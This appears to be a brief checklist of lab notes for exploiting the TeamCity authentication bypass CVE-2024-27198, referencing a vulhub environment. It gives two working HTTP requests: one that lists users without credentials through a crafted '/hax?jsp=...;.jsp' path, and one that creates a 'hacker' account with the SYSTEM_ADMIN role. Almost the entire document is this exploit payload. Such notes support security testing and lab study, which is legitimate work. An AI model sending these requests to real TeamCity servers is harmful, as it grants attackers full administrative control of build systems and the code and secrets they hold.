- TeamCity Version 2023.05.4
	- [ ] `github.com/vulhub/vulhub/tree/master/teamcity/CVE-2024-27198`
	- [ ] Verify the vulnerability by listing all admin users without any credentials:
		```
				GET /hax?jsp=/app/rest/users;.jsp HTTP/1.1
		Host: your-ip:8111
		```
	- [ ] Create a new user with the `SYSTEM_ADMIN`
		```
				POST /hax?jsp=/app/rest/users;.jsp HTTP/1.1
		Host: your-ip:8111
		Content-Type: application/json
		
		{"username": "hacker", "password": "hacker", "roles": {"role": [{"roleId": "SYSTEM_ADMIN", "scope": "g"}]}}
		```

